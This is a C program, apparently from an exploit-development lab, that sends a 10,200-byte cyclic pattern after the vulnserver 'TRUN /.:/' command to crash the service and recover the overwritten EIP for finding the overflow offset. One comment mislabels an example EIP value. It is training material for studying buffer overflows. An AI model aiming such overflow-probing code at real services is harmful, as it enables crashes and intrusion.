/* victim_helper.c
 * Pure‑C helper – works on any Windows box, no msf‑pattern_create needed.
 * It builds the Metasploit pattern itself, sends it, and then asks you
 * to paste the crashed EIP value into C:\temp\crash_eip.txt.
 */

#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#include <stdint.h>

#pragma comment(lib, "ws2_32.lib")

#define TARGET_IP "10.10.1.129" /* IP of the VM running vulnserver */
#define TARGET_PORT 9999
#define PAT_LEN 10200 /* length of the pattern we will generate */
#define OUTFILE "C:\\temp\\crash_eip.txt"

/* --------------------------------------------------------------
   Metasploit‑style pattern generator (same algorithm as
   msf-pattern_create).  Returns a malloc‑ed buffer of size len.
   -------------------------------------------------------------- */
static char *gen_pattern(size_t len)
{
    const char *set1 = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
    const char *set2 = "abcdefghijklmnopqrstuvwxyz";
    const char *set3 = "0123456789";
    size_t i = 0, a = 0, b = 0, c = 0;
    char *buf = (char *)malloc(len);
    if (!buf)
        return NULL;

    while (i < len)
    {
        buf[i++] = set1[a];
        if (i == len)
            break;
        buf[i++] = set2[b];
        if (i == len)
            break;
        buf[i++] = set3[c];

        /* advance the three counters */
        if (++c == 10)
        {
            c = 0;
            if (++b == 26)
            {
                b = 0;
                if (++a == 26)
                    a = 0;
            }
        }
    }
    return buf;
}

/* -------------------------------------------------------------- */
int main(void)
{
    WSADATA wsa;
    SOCKET s;
    struct sockaddr_in server;
    char *pattern;
    int pat_len, sent, total_sent;

    /* 1️⃣ generate the pattern */
    pattern = gen_pattern(PAT_LEN);
    if (!pattern)
    {
        printf("[-] malloc failed\n");
        return 1;
    }

    /* 2️⃣ init Winsock */
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
    {
        printf("[-] WSAStartup failed\n");
        free(pattern);
        return 1;
    }

    /* 3️⃣ create socket */
    s = socket(AF_INET, SOCK_STREAM, 0);
    if (s == INVALID_SOCKET)
    {
        printf("[-] socket() failed\n");
        WSACleanup();
        free(pattern);
        return 1;
    }

    server.sin_family = AF_INET;
    server.sin_addr.s_addr = inet_addr(TARGET_IP);
    server.sin_port = htons(TARGET_PORT);

    /* 4️⃣ connect */
    if (connect(s, (struct sockaddr *)&server, sizeof(server)) != 0)
    {
        printf("[-] cannot connect to %s:%d\n", TARGET_IP, TARGET_PORT);
        closesocket(s);
        WSACleanup();
        free(pattern);
        return 1;
    }

    /* 5️⃣ send "TRUN /.:/" */
    sent = send(s, "TRUN /.:/", 9, 0);
    if (sent != 9)
    {
        printf("[-] send TRUN failed\n");
        closesocket(s);
        WSACleanup();
        free(pattern);
        return 1;
    }

    /* 6️⃣ send the pattern (may need to loop because send can be partial) */
    total_sent = 0;
    while (total_sent < PAT_LEN)
    {
        sent = send(s, pattern + total_sent, PAT_LEN - total_sent, 0);
        if (sent == SOCKET_ERROR)
        {
            printf("[-] send pattern failed\n");
            break;
        }
        total_sent += sent;
    }

    printf("[*] Sent %d bytes of pattern (expected %d)\n", total_sent, PAT_LEN);
    closesocket(s);
    WSACleanup();
    free(pattern);

    /* 7️⃣ give the crash a moment to happen */
    Sleep(3000);

    /* 8️⃣ ask the user to copy the EIP value from Immunity */
    printf("[*] Crash should have occurred.\n");
    printf("    Open Immunity Debugger, look at the Log window – it will show something like:\n");
    printf("        0x625011AF  (the overwritten EIP)\n");
    printf("    Copy that value (including the leading 0x) into the file:\n");
    printf("        %s\n", OUTFILE);
    printf("    Press ENTER when you have saved the file...\n");
    getchar();

    return 0;
}
